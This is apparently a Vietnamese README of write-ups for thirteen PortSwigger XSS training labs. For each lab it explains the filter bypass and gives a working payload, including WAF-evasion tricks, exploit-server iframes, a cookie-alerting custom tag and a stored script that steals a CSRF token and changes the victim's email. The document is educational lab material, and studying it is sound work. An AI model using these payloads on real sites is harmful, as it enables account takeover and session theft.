# PortSwigger Web Security Academy – Cross-Site Scripting (XSS) Write-ups

Tổng hợp write-up các lab **Cross-Site Scripting (XSS)** trên [PortSwigger Web Security Academy](https://portswigger.net/web-security/cross-site-scripting): phân tích, cách bypass bộ lọc và payload khai thác cho từng lab.

> ⚠️ **Disclaimer:** Nội dung chỉ phục vụ mục đích học tập, thực hành trên môi trường lab hợp pháp của PortSwigger. Không sử dụng các kỹ thuật này trên hệ thống mà bạn không được phép kiểm thử.

---

## 📚 Mục lục

- [Tổng quan về XSS](#-tổng-quan-về-xss)
- [Danh sách lab](#-danh-sách-lab)
- **DOM-based XSS**
  1. [DOM XSS in `document.write` sink using source `location.search` inside a select element](#1-dom-xss-in-documentwrite-sink-using-source-locationsearch-inside-a-select-element)
  2. [DOM XSS in AngularJS expression with angle brackets and double quotes HTML-encoded](#2-dom-xss-in-angularjs-expression-with-angle-brackets-and-double-quotes-html-encoded)
  3. [Reflected DOM XSS](#3-reflected-dom-xss)
  4. [Stored DOM XSS](#4-stored-dom-xss)
- **Bypass WAF / Context**
  5. [Reflected XSS into HTML context with most tags and attributes blocked](#5-reflected-xss-into-html-context-with-most-tags-and-attributes-blocked)
  6. [Reflected XSS into HTML context with all tags blocked except custom ones](#6-reflected-xss-into-html-context-with-all-tags-blocked-except-custom-ones)
  7. [Reflected XSS with some SVG markup allowed](#7-reflected-xss-with-some-svg-markup-allowed)
  8. [Reflected XSS in canonical link tag](#8-reflected-xss-in-canonical-link-tag)
  9. [Reflected XSS into a JavaScript string with single quote and backslash escaped](#9-reflected-xss-into-a-javascript-string-with-single-quote-and-backslash-escaped)
  10. [Reflected XSS into a JavaScript string with angle brackets and double quotes HTML-encoded and single quotes escaped](#10-reflected-xss-into-a-javascript-string-with-angle-brackets-and-double-quotes-html-encoded-and-single-quotes-escaped)
  11. [Stored XSS into `onclick` event with angle brackets and double quotes HTML-encoded and single quotes and backslash escaped](#11-stored-xss-into-onclick-event-with-angle-brackets-and-double-quotes-html-encoded-and-single-quotes-and-backslash-escaped)
  12. [Reflected XSS into a template literal with angle brackets, single, double quotes, backslash and backticks Unicode-escaped](#12-reflected-xss-into-a-template-literal-with-angle-brackets-single-double-quotes-backslash-and-backticks-unicode-escaped)
- **Khai thác XSS**
  13. [Exploiting XSS to bypass CSRF defenses](#13-exploiting-xss-to-bypass-csrf-defenses)

---

## 🧠 Tổng quan về XSS

**Cross-Site Scripting (XSS)** là lỗ hổng cho phép kẻ tấn công chèn JavaScript vào trang web để đoạn mã đó chạy trong trình duyệt của nạn nhân. Khi chạy được JS, kẻ tấn công có thể đánh cắp cookie/session, giả mạo giao diện, thực hiện hành động thay nạn nhân, ...

Có 3 loại chính:

- **Reflected XSS:** payload nằm trong request (ví dụ tham số URL), server phản hồi lại ngay.
- **Stored XSS:** payload được lưu vào database rồi hiển thị cho nhiều người dùng.
- **DOM-based XSS:** lỗ hổng nằm hoàn toàn ở phía client — JavaScript trên trang lấy dữ liệu từ *source* (như `location.search`) và đưa vào DOM (*sink*) một cách không an toàn, server không hề can thiệp.

| Loại               | Server nhét payload vào đâu | Sink nằm ở đâu              |
|--------------------|-----------------------------|-----------------------------|
| Reflected XSS      | Thẳng vào HTML              | Server (HTML)               |
| DOM XSS            | Không đụng tới              | Client (JS)                 |
| Reflected DOM XSS  | Vào JS/JSON response        | Client (JS, ví dụ `eval`)   |

### AngularJS Template Injection

Thông thường để chặn XSS, web sẽ mã hoá dấu ngoặc nhọn `< >` thành `&lt; &gt;`, nghĩa là không thể chèn `<script>` hay `<img onerror=...>` được nữa. Nhưng khi trang dùng **AngularJS**:

- AngularJS quét nội dung HTML bên trong phần tử có thuộc tính `ng-app` (directive).
- Bất cứ thứ gì nằm trong `{{ }}` sẽ được Angular hiểu là một **expression** và thực thi.

👉 Điểm mấu chốt: `{{ }}` **không cần** `<` hay `>`. Vì vậy dù trang có encode dấu ngoặc nhọn, ta vẫn chèn được code qua Angular expression.

---

## 📋 Danh sách lab

| #  | Lab | Kỹ thuật chính | Payload |
|----|-----|----------------|---------|
| 1  | DOM XSS in `document.write` inside a select element | Thoát khỏi `<select>` | `"></select><img src=1 onerror=alert(1)>` |
| 2  | DOM XSS in AngularJS expression | AngularJS expression | `{{$on.constructor('alert(1)')()}}` |
| 3  | Reflected DOM XSS | Escape dấu `\` | `\"-alert(1)}//` |
| 4  | Stored DOM XSS | `replace()` chỉ thay lần đầu | `<><img src=1 onerror=alert(1)>` |
| 5  | Most tags and attributes blocked | Brute-force tag/event + iframe `onresize` | `<body onresize=print()>` |
| 6  | All tags blocked except custom ones | Custom tag + `onfocus` + `#id` | `<xss id=x onfocus=alert(document.cookie) tabindex=1>#x` |
| 7  | Some SVG markup allowed | `<animatetransform onbegin>` | `<svg><animatetransform onbegin=alert(1)>` |
| 8  | Canonical link tag | `accesskey` + `onclick` | `'accesskey='x'onclick='alert(1)` |
| 9  | JS string, `'` and `\` escaped | Đóng thẻ `</script>` | `</script><script>alert(1)</script>` |
| 10 | JS string, `<>"` encoded, `'` escaped | Escape ngược dấu `\` | `\'-alert(1)//` |
| 11 | Stored XSS into `onclick` event | HTML entity `&apos;` | `http://example?&apos;-alert(1)-&apos;` |
| 12 | Template literal Unicode-escaped | `${}` interpolation | `${alert(1)}` |
| 13 | Exploiting XSS to bypass CSRF defenses | Đọc CSRF token bằng XHR | Xem chi tiết bên dưới |

---

## DOM-based XSS

### 1. DOM XSS in `document.write` sink using source `location.search` inside a select element

**Phân tích:** Trang dùng hàm `document.write` để ghi dữ liệu ra trang, với dữ liệu lấy từ source `location.search` mà attacker kiểm soát qua URL. Dữ liệu được nhúng bên trong một phần tử `<select>`.

![](images/01.png)

**Khai thác:** Thoát khỏi thẻ `<select>` hiện tại bằng thẻ đóng `</select>`, sau đó chèn thẻ `<img>` với thuộc tính `onerror` chứa mã JavaScript, được kích hoạt khi ảnh không tải được.

```
/product?productId=1&storeId="></select><img src=1 onerror=alert(1)>
```

![](images/02.png)

---

### 2. DOM XSS in AngularJS expression with angle brackets and double quotes HTML-encoded

**Phân tích:** Khi tìm kiếm với các ký tự đặc biệt `<`, `>` và `"`, ứng dụng tự động encode: `<` → `&lt;`, `>` → `&gt;`, `"` → `&quot;`.

![](images/03.png)

Tuy nhiên các ký tự `{`, `}`, `(`, `)`, `.`, `'` không hề bị lọc. Vì trang nằm trong phạm vi `ng-app`, mọi cú pháp `{{ }}` sẽ được AngularJS diễn giải và thực thi như một expression.

**Payload:**

```
{{$on.constructor('alert(1)')()}}
```

![](images/04.png)

---

### 3. Reflected DOM XSS

**Phân tích:** Khi tìm kiếm với dấu nháy kép `"`, ứng dụng escape thành `\"`.

![](images/05.png)

**Khai thác:** Thêm `\` phía trước để chuỗi trở thành `\\"` — dấu `\` của server bị chính dấu `\` của ta escape, nên dấu `"` lại có hiệu lực, giúp thoát khỏi chuỗi hiện tại và chèn biểu thức JavaScript gọi `alert(1)`.

**Payload:**

```
\"-alert(1)}//
```

![](images/06.png)

---

### 4. Stored DOM XSS

**Phân tích:** Từ source code, hàm escape cố gắng thay `<` và `>` thành `&lt;` và `&gt;`, tuy nhiên dùng `replace()` với chuỗi nên **chỉ thay thế lần xuất hiện đầu tiên**.

![](images/07.png)

**Khai thác:** Chèn thêm `<>` ở đầu để nó bị "lọc", phần payload phía sau được giữ nguyên.

**Payload:**

```html
<><img src=1 onerror=alert(1)>
```

![](images/08.png)

---

## Bypass WAF / Context

### 5. Reflected XSS into HTML context with most tags and attributes blocked

**Bước 1 – Tìm tag được phép:** Hầu hết các tag bị WAF chặn, nên dùng **Burp Intruder** với danh sách tag từ [XSS cheat sheet](https://portswigger.net/web-security/cross-site-scripting/cheat-sheet). Kết quả: `body` được phép.

```
<§§>
```

![](images/09.png)

**Bước 2 – Tìm event được phép:** Tiếp tục brute-force event trên `<body>`. Cần một event vượt qua được bộ lọc và **tự kích hoạt** mà không cần tương tác → `onresize`.

```
<body%20§§=1>
```

![](images/10.png)

**Bước 3 – Khai thác qua Exploit Server:** Dùng `<iframe>` tải trang mục tiêu với tham số `search` chứa `<body onresize=print()>`. Thuộc tính `onload` của iframe thay đổi chiều rộng sau khi tải xong → kích thước nội dung thay đổi → kích hoạt `onresize` → thực thi `print()`.

```html
<iframe src="https://LAB-ID.web-security-academy.net/?search=%22%3E%3Cbody%20onresize=print()%3E"
        onload=this.style.width='100px'>
</iframe>
```

Khi nạn nhân truy cập Exploit Server, iframe tải trang mục tiêu và tự kích hoạt `print()` — khai thác Reflected XSS mà không cần nạn nhân tương tác trực tiếp với phần tử bị chèn.

![](images/11.png)

---

### 6. Reflected XSS into HTML context with all tags blocked except custom ones

**Phân tích:** Tất cả các thẻ HTML chuẩn bị chặn, trừ **custom tag**. Ta tự tạo một thẻ tuỳ ý có `id`, `tabindex` và `onfocus`; phần `#x` ở cuối URL khiến trình duyệt tự focus vào phần tử → kích hoạt `onfocus`.

**Payload (gửi qua Exploit Server):**

```html
<script>
location = 'https://LAB-ID.web-security-academy.net/?search=<xss id=x onfocus=alert(document.cookie) tabindex=1>#x';
</script>
```

![](images/12.png)
![](images/13.png)

---

### 7. Reflected XSS with some SVG markup allowed

**Bước 1 – Tìm tag được phép:** Dùng Burp Intruder với danh sách tag từ cheat sheet → `<svg>` và `<animatetransform>` được phép.

```
<§§>
```

![](images/14.png)

**Bước 2 – Tìm event được phép:** Brute-force event trên `<animatetransform>` → `onbegin` vượt qua được bộ lọc.

```
<svg><animatetransform%20§§=1>
```

![](images/15.png)

**Bước 3 – Khai thác** qua ô search:

```html
<svg><animatetransform onbegin=alert(1)>
```

![](images/16.png)

---

### 8. Reflected XSS in canonical link tag

**Phân tích:** Ký tự `<` và `>` bị escape, nhưng dấu nháy đơn `'` không bị xử lý → có thể thoát khỏi thuộc tính hiện tại của thẻ `<link rel="canonical">` và chèn thuộc tính mới.

Vì phần tử `<link>` không hiển thị nên không thể click chuột. Để vượt qua, dùng thuộc tính `accesskey` gán phím tắt cho phần tử; khi người dùng nhấn tổ hợp phím tương ứng (ví dụ `Alt+Shift+X`), sự kiện `onclick` sẽ được kích hoạt.

**Payload:**

```
'accesskey='x'onclick='alert(1)
```

![](images/17.png)

---

### 9. Reflected XSS into a JavaScript string with single quote and backslash escaped

**Phân tích:** Dấu nháy đơn `'` bị chuyển thành `\'`, dấu `\` bị chuyển thành `\\`.

![](images/18.png)

Tuy nhiên `<` và `>` **không** bị escape → có thể thoát khỏi ngữ cảnh JavaScript bằng cách đóng thẻ `<script>` hiện tại (HTML parser xử lý `</script>` trước JS parser).

**Payload:**

```html
</script><script>alert(1)</script>
```

![](images/19.png)

---

### 10. Reflected XSS into a JavaScript string with angle brackets and double quotes HTML-encoded and single quotes escaped

**Phân tích:** `<`, `>` → `&lt;`, `&gt;`; `"` → `&quot;`; `'` → `\'`.

![](images/20.png)

Tuy nhiên ký tự `\` không bị lọc. Gửi `\'` → server biến thành `\\'`: dấu `\` đầu escape dấu `\` thứ hai, dấu `'` thoát khỏi chuỗi. Sau đó dùng toán tử `-` kết hợp `alert(1)` để buộc trình duyệt thực thi hàm, và `//` để comment phần còn lại, tránh lỗi cú pháp.

**Payload:**

```
\'-alert(1)//
```

![](images/21.png)
![](images/22.png)

---

### 11. Stored XSS into `onclick` event with angle brackets and double quotes HTML-encoded and single quotes and backslash escaped

**Phân tích:** `<`, `>`, `"` bị HTML-encode; `'` và `\` bị escape. Input (trường *website* của comment) được đặt bên trong thuộc tính `onclick`.

![](images/23.png)

**Khai thác:** Dùng HTML entity của dấu nháy đơn là `&apos;`. Server xem đây là chuỗi vô hại nên không lọc, nhưng khi trình duyệt parse thuộc tính HTML, `&apos;` được giải mã thành `'` **trước** khi JavaScript trong `onclick` chạy → thoát khỏi chuỗi JS khi nạn nhân click.

**Payload:**

```
http://example?&apos;-alert(1)-&apos;
```

![](images/24.png)

---

### 12. Reflected XSS into a template literal with angle brackets, single, double quotes, backslash and backticks Unicode-escaped

**Phân tích:** Các ký tự đặc biệt đều bị Unicode-escape: `<` → `<`, `>` → `>`, `"` → `"`, `'` → `'`, `` ` `` → ```, `\` → `\`.

![](images/25.png)

**Khai thác:** Input nằm trong một **template literal** (chuỗi bọc bởi backtick). Ta lợi dụng cơ chế *expression interpolation* — cú pháp `${...}` cho phép thực thi biểu thức JavaScript bên trong template literal, không cần thoát khỏi chuỗi.

**Payload:**

```
${alert(1)}
```

![](images/26.png)

---

## Khai thác XSS

### 13. Exploiting XSS to bypass CSRF defenses

**Phân tích:** Sau khi đăng nhập, chức năng đổi email được bảo vệ bằng **CSRF token** (một chuỗi ngẫu nhiên gắn với session).

![](images/27.png)

**Khai thác:** Không chỉ dừng ở việc chứng minh thực thi JavaScript, ta dùng XSS để thực hiện hành động thay mặt người dùng trong **cùng origin**. Chèn script vào phần comment của bài post; khi nạn nhân xem bài viết, script chạy trong origin của website, đọc CSRF token từ trang `/my-account` rồi gửi request đổi email bằng phiên đăng nhập của nạn nhân.

**Payload:**

```html
<script>
var req = new XMLHttpRequest();
req.onload = handleResponse;
req.open('get', '/my-account', true);
req.send();
function handleResponse(e) {
    var token = this.responseText.match(/name="csrf" value="([^"]+)"/)[1];
    var changeReq = new XMLHttpRequest();
    changeReq.open('post', '/my-account/change-email', true);
    changeReq.send('csrf=' + token + '&email=attacker@evil.com');
}
</script>
```

![](images/28.png)

---

## 🛠️ Công cụ sử dụng

- [Burp Suite](https://portswigger.net/burp) (Proxy, Repeater, Intruder)
- [PortSwigger XSS Cheat Sheet](https://portswigger.net/web-security/cross-site-scripting/cheat-sheet)
- Browser DevTools

## 📖 Tham khảo

- [PortSwigger – Cross-site scripting](https://portswigger.net/web-security/cross-site-scripting)
- [PortSwigger – DOM-based XSS](https://portswigger.net/web-security/cross-site-scripting/dom-based)
- [PortSwigger – XSS contexts](https://portswigger.net/web-security/cross-site-scripting/contexts)
- [OWASP – XSS Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Cross_Site_Scripting_Prevention_Cheat_Sheet.html)
